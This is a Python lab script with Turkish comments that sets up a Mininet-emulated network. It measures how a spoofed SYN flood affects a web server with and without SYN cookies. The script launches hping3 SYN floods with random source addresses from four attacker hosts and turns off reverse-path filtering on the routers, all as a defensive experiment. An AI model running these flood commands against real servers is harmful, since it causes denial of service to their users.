#!/usr/bin/env python3
"""Kisi 2 - SYN flood deneyi.

Uc durumu pes pese olcer ve karsilastirir:
  1) Saldiri yok  (normal durum)
  2) Saldiri var, savunma YOK  (SYN cookies kapali)
  3) Saldiri var, SYN cookies ACIK  (muhdahale)

Her durumda: sunucudaki yarim baglanti sayisi (kuyruk), k1 kullanicisinin
baglanti basari orani ve ortalama sayfa acilma suresi olculur.

Kullanim:
  sudo python3 syn_deney.py
"""
import os
import sys
import time

from mininet.clean import cleanup

from ag import agi_kur, agi_kapat, SUNUCULAR

WEB = SUNUCULAR["web"]
SALDIRGANLAR = ["a1", "a2", "a3", "a4"]


def olcum(net, deneme=10, zaman=2):
    """k1'den web sunucusuna 'deneme' kez baglan. Basari sayisi ve ort. sure."""
    k1 = net["k1"]
    basari = 0
    sureler = []
    for _ in range(deneme):
        out = k1.cmd(
            "curl -s -o /dev/null -w '%%{http_code} %%{time_total}' "
            "--max-time %d http://%s/ 2>/dev/null" % (zaman, WEB)
        ).strip()
        p = out.split()
        if len(p) == 2 and p[0] == "200":
            basari += 1
            try:
                sureler.append(float(p[1]))
            except ValueError:
                pass
    ort = sum(sureler) / len(sureler) if sureler else 0.0
    return basari, deneme, ort


def kuyruk(net):
    """Sunucuda yarim kalmis (SYN-RECV) baglantilari say."""
    out = net["web"].cmd("ss -tan 2>/dev/null | grep -c SYN-RECV").strip()
    try:
        return int(out)
    except ValueError:
        return -1


def savunma(net, acik):
    web = net["web"]
    web.cmd("sysctl -w net.ipv4.tcp_syncookies=%d" % (1 if acik else 0))
    web.cmd("sysctl -w net.ipv4.tcp_max_syn_backlog=64")
    web.cmd("sysctl -w net.core.somaxconn=64")
    web.cmd("sysctl -w net.ipv4.conf.all.rp_filter=0")
    web.cmd("sysctl -w net.ipv4.conf.default.rp_filter=0")


def saldiri_baslat(net):
    procs = []
    for a in SALDIRGANLAR:
        p = net[a].popen(
            "/usr/sbin/hping3 -S --rand-source -p 80 --flood %s" % WEB, shell=True
        )
        procs.append(p)
    return procs


def saldiri_durdur(net, procs):
    for a in SALDIRGANLAR:
        net[a].cmd("pkill -9 -f hping3")
    for p in procs:
        try:
            p.kill()
        except Exception:
            pass
    time.sleep(1)


def senaryo(net, ad, saldiri, defans_acik):
    savunma(net, defans_acik)
    procs = []
    if saldiri:
        procs = saldiri_baslat(net)
        time.sleep(3)   # saldirinin oturmasi icin bekle
    q = kuyruk(net) if saldiri else 0
    basari, toplam, ort = olcum(net)
    if saldiri:
        saldiri_durdur(net, procs)
    print("%-32s | kuyruk(yarim): %4d | basari: %2d/%d | ort sure: %6.0f ms"
          % (ad, q, basari, toplam, ort * 1000), flush=True)
    time.sleep(2)



def rp_filter_kapat(net):
    """Yonlendiricilerin sahte-kaynakli paketleri dusurmesini engeller.
    (conf.all yetmiyor; her arayuzde ayri ayri kapatmak gerekiyor.)"""
    for ad in ("r1", "r2", "r3", "r4", "r5"):
        r = net[ad]
        r.cmd("sysctl -w net.ipv4.conf.all.rp_filter=0")
        for i in r.intfNames():
            if i and i != "lo":
                r.cmd("sysctl -w net.ipv4.conf.%s.rp_filter=0" % i)


def main():
    if os.geteuid():
        sys.exit("Basina sudo yaz: sudo python3 syn_deney.py")
    print("Yarim kalmis eski ag temizleniyor...", flush=True)
    cleanup()
    print("Ag kuruluyor (10-20 sn surebilir)...", flush=True)
    net = agi_kur(kullanici=10, gecikme=False)
    rp_filter_kapat(net)
    # Sahte kaynakli adreslere giden SYN-ACK cevaplari, kapali agda
    # "adres yok" (ICMP unreachable) uretmesin; sessizce dusurulsun ki
    # yarim baglantilar kuyrukta biriksin (gercek internetteki gibi).
    net["r4"].cmd("ip route add blackhole default 2>/dev/null")
    net["r5"].cmd("sysctl -w net.ipv4.icmp_ratelimit=0 >/dev/null 2>&1")
    try:
        print("\n==================== SYN FLOOD DENEYI ====================\n",
              flush=True)
        senaryo(net, "1) Saldiri YOK", saldiri=False, defans_acik=False)
        senaryo(net, "2) Saldiri VAR, savunma YOK", saldiri=True, defans_acik=False)
        senaryo(net, "3) Saldiri VAR, SYN cookies ACIK", saldiri=True, defans_acik=True)
        print("\nYorum:")
        print(" - 2. satirda kuyruk dolmali ve basari dusmeli (saldiri ise yariyor).")
        print(" - 3. satirda SYN cookies sayesinde kuyruk ~0, basari yuksek olmali.")
        print("\nBittiginde ag kendiliginden kapanir.", flush=True)
    finally:
        agi_kapat(net)


if __name__ == "__main__":
    main()
